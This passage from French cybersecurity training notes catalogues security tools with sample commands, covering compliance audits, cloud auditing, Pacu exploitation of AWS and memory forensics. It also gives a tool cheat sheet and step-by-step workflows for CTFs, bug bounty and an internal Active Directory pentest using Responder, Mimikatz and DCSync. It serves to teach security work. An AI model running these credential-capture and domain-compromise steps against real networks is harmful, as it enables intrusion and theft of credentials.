2. Configurer les credentials d'authentification
3. Lancer le scan
4. Rapport de gaps de conformité par contrôle
```

---

### OpenSCAP / Compliance Linux

**Couleur** : GRC / Blue

**Quoi** : Outil open source pour évaluer la conformité Linux (NIST, DISA STIGs).

```bash
# Évaluer un système contre un benchmark
oscap xccdf eval --profile xccdf_org.ssgproject.content_profile_cis --results-arf results.xml /usr/share/xml/scap/ssg/content/ssg-rhel8-ds.xml

# Générer un rapport HTML
oscap xccdf generate report results.xml > report.html
```

---

### Nipper / Audit de configuration réseau

**Couleur** : GRC

**Quoi** : Audit des configurations de équipements réseau (Cisco, Juniper, Fortinet).

**Capacité** : Analyser un fichier de config réseau et identifier les vulnérabilités/non-conformités.

---

### Lynis / Audit de hardening Linux

**Couleur** : Blue / GRC

**Quoi** : Audit complet de la configuration de hardening sur Linux.

```bash
# Lancer un audit complet
sudo lynis audit system

# Voir le rapport
sudo cat /var/log/lynis-report.dat
```

---

## 12. Outils Cloud Security

### ScoutSuite / Audit multi-cloud

**Couleur** : Red / Blue / GRC

**Quoi** : Audit de sécurité multi-cloud (AWS, Azure, GCP, Alibaba, Oracle).

```bash
# AWS
scout aws --report-dir ./report

# Azure
scout azure --user-account --report-dir ./report

# GCP
scout gcp --service-account key.json --report-dir ./report
```

**Capacités** : Identifie les buckets publics, IAM mal configuré, sécurité groupes ouverts, etc.

---

### Prowler / Audit AWS

**Couleur** : Blue / GRC

**Quoi** : Audit de sécurité spécifique AWS, basé sur les standards (CIS, NIST, HIPAA).

```bash
# Audit complet
prowler -M html

# Checks spécifiques
prowler -c check11,check12

# Compliance CIS
prowler -g cislevel1
```

---

### Pacu / Exploitation cloud AWS

**Couleur** : Red

**Quoi** : Framework offensif pour AWS (équivalent Metasploit pour le cloud).

```bash
# Lancer Pacu
pacu

# Modules d'exploitation
Pacu > search iam
Pacu > use iam__enum_users_roles_policies_groups
Pacu > run
```

---

### CloudGoat / Lab AWS volontairement vulnérable

**Couleur** : Red / Training

**Quoi** : Environnement AWS avec scenarios d'attaque pré-construits pour s'entraîner.

---

## 13. Forensics et Incident Response

### Autopsy / Forensics graphique

**Couleur** : Blue / DFIR

**Quoi** : Plateforme d'analyse forensique avec interface graphique. Standard pour l'analyse de disques.

**Capacités** :
- Analyse de timelines
- Récupération de fichiers supprimés
- Analyse d'historique web
- Extraction de métadonnées EXIF
- Hashing et comparaison

---

### Volatility / Forensics mémoire

**Couleur** : Blue / DFIR

**Quoi** : Analyse forensique de dumps de mémoire RAM.

```bash
# Identifier le profil (OS)
volatility -f memory.dump imageinfo

# Lister les processus
volatility -f memory.dump --profile=Win10x64 pslist

# Lister les connexions réseau
volatility -f memory.dump --profile=Win10x64 netscan

# Extraire un processus
volatility -f memory.dump --profile=Win10x64 procdump -p 1234 -D output/

# Extraire les hashes (LSASS dump)
volatility -f memory.dump --profile=Win10x64 hashdump
```

**Pourquoi forensics mémoire** : Détecte les malwares qui ne touchent pas le disque (in-memory only).

---

### GRR / Forensics distant à grande échelle

**Couleur** : Blue / DFIR

**Quoi** : Plateforme Google pour faire du forensics sur des milliers de machines simultanément.

---

### Velociraptor / Endpoint forensics moderne

**Couleur** : Blue / DFIR

**Quoi** : Forensics et threat hunting endpoint, alternative moderne à GRR.

```vql
# Velociraptor Query Language (VQL)
SELECT * FROM glob(globs="C:/Users/*/AppData/Local/*.exe")
SELECT * FROM pslist() WHERE Name =~ "powershell"
```

---

### CyberChef / "The Cyber Swiss Army Knife"

**Couleur** : Universel

**Quoi** : Outil web pour encoder/décoder/manipuler des données. Indispensable.

**Capacités** :
- Base64, URL, Hex encoding/decoding
- Encryption/decryption (AES, RSA, etc.)
- Hashing (MD5, SHA, etc.)
- Decompression (gzip, deflate)
- Regex
- Plus de 300 opérations

URL : https://gchq.github.io/CyberChef/

---

## 14. Cheat sheet / Quel outil pour quelle situation

```
SITUATION                                   → OUTIL PRINCIPAL

═══ RECONNAISSANCE ═══
Démarrer une mission                        → nmap (toujours)
Énumération sous-domaines                   → subfinder + amass
OSINT emails/employés                       → theHarvester
Infrastructure exposée                      → Shodan / Censys
Investigation graphique                     → Maltego

═══ SCAN RÉSEAU ═══
Scan rapide grosses plages                  → masscan
Scan détaillé d'une machine                 → nmap -sV -sC -p- -A
Analyse de trafic en live                   → Wireshark
Capture PCAP                                → tcpdump
Vulnérabilités connues sur infrastructure   → Nessus / OpenVAS

═══ WEB PENTEST ═══
Intercepter et modifier des requêtes        → Burp Suite
Alternative open source à Burp              → OWASP ZAP
Brute force répertoires/paramètres          → ffuf (préféré) ou gobuster
SQL injection automatisée                   → sqlmap
WordPress spécifique                        → wpscan
Scanner web rapide (CTF)                    → nikto
Identification de stack technique           → whatweb / wappalyzer

═══ EXPLOITATION ═══
Framework d'exploits                        → Metasploit
Recherche d'exploits offline                → searchsploit
Génération de payloads                      → msfvenom
Connexion réseau bas niveau / reverse shell → netcat (nc)

═══ CRACKING ═══
Hashes (avec GPU)                           → hashcat
Hashes (CPU, formats exotiques)             → John the Ripper
Brute force online (SSH, FTP, HTTP)         → hydra
Wi-Fi WPA/WPA2                              → aircrack-ng + hashcat

═══ ACTIVE DIRECTORY ═══
Cartographie graphique AD                   → BloodHound
Énumération massive AD                      → CrackMapExec (CME)
Capture hashes NTLM                         → Responder
Attaques Kerberos                           → Impacket (GetUserSPNs, GetNPUsers)
Extraction credentials Windows              → Mimikatz
DCSync attack                               → impacket-secretsdump

═══ POST-EXPLOITATION ═══
C2 commercial (Red Team)                    → Cobalt Strike
C2 open source                              → Sliver
Lateral movement Windows                    → CrackMapExec, Impacket
PowerShell post-exploit                     → Empire (legacy) / Nishang

═══ BLUE TEAM ═══
SIEM commercial                             → Splunk
SIEM open source                            → Elastic (ELK) / Wazuh
IDS/IPS                                     → Suricata / Snort
Analyse de trafic comportementale           → Zeek
Détection de malware (règles)               → YARA
Règles SIEM universelles                    → Sigma

═══ PURPLE TEAM ═══
Tests d'attaque atomiques                   → Atomic Red Team
Émulation d'adversaires                     → CALDERA
Cartographie ATT&CK                         → MITRE ATT&CK Navigator

═══ GRC / AUDIT ═══
Compliance scans automatisés                → Nessus Compliance / OpenSCAP
Audit configurations réseau                 → Nipper
Audit hardening Linux                       → Lynis

═══ CLOUD ═══
Audit multi-cloud                           → ScoutSuite
Audit AWS spécifique                        → Prowler
Exploitation AWS                            → Pacu

═══ FORENSICS / DFIR ═══
Analyse de disque                           → Autopsy
Analyse mémoire RAM                         → Volatility
Forensics à grande échelle                  → GRR / Velociraptor
Manipulation de données                     → CyberChef
```

---

## Workflow type par contexte (pour aller plus loin)

### CTF web
```
1. whatweb / wappalyzer → identifier la stack
2. ffuf → trouver les endpoints cachés
3. Burp Suite → analyser et exploiter
4. sqlmap → si SQLi détectée
```

### CTF machine (Linux/Windows)
```
1. nmap -sV -sC -p- → scan complet
2. Énumération par service (ffuf si web, smbclient si SMB, etc.)
3. searchsploit → exploits publics
4. Metasploit → si CVE exploitable
5. LinPEAS / WinPEAS → privilege escalation
```

### Pentest AD interne
```
1. Responder → capture initiale de hashes
2. hashcat → cracking
3. CrackMapExec → tester credentials sur tout le réseau
4. BloodHound → cartographie et chemins d'attaque
5. Impacket → Kerberoasting, AS-REP Roasting
6. Mimikatz → extraction credentials Windows
7. impacket-secretsdump → DCSync = game over
```

### Bug bounty
```
1. subfinder + amass → énumération sous-domaines
2. httpx → hosts vivants
3. gau / waybackurls → endpoints historiques
4. Burp Suite → analyse manuelle des endpoints intéressants
5. Param Miner + ParamSpider → découverte de paramètres cachés
6. nuclei → templates de vulnérabilités connues
```

### Investigation SOC
```
1. Splunk / ELK → recherche d'IoCs (Indicators of Compromise)
2. Wireshark → analyse de trafic suspect
3. YARA → scan de fichiers/processus
4. Volatility → si dump mémoire disponible
5. MITRE ATT&CK → identifier les TTPs de l'attaquant
6. Sigma → écrire des règles de détection
```

### Purple team exercise
```
1. ATT&CK Navigator → choisir techniques à tester
2. Atomic Red Team → exécuter les tests
3. Splunk / ELK → vérifier la détection
4. Sigma → améliorer les règles
5. Re-test → mesurer l'amélioration
```

---

## Ce qui distingue un junior d'un senior

**Connaître les outils n'est pas suffisant. Ce qui distingue :**

- **Connaître l'outil ET ses limites** / Quand ne pas l'utiliser
- **Adapter au contexte** / Pas le même outil en CTF qu'en pentest pro
- **Comprendre ce qu'il fait sous le capot** / Pas juste copier les commandes
- **Combiner les outils** / Le vrai pentest c'est nmap + Burp + custom scripts
- **Savoir documenter** / Un outil sans rapport n'a aucune valeur

---

## Références

- **Kali Tools Listing** : https://www.kali.org/tools/
- **HackTricks** : https://book.hacktricks.xyz/
- **MITRE ATT&CK** : https://attack.mitre.org/
- **PayloadsAllTheThings** : https://github.com/swisskyrepo/PayloadsAllTheThings
- **SecLists** : https://github.com/danielmiessler/SecLists
- **Awesome Pentest** : https://github.com/enaqx/awesome-pentest
- **Awesome Blue Team** : https://github.com/fabacab/awesome-cybersecurity-blueteam
- **GTFOBins (LOLBAS Linux)** : https://gtfobins.github.io/
- **LOLBAS (Windows)** : https://lolbas-project.github.io/

---

*Notes de formation / Jedha Cybersécurité / Fullstack RNCP Niveau 6.*
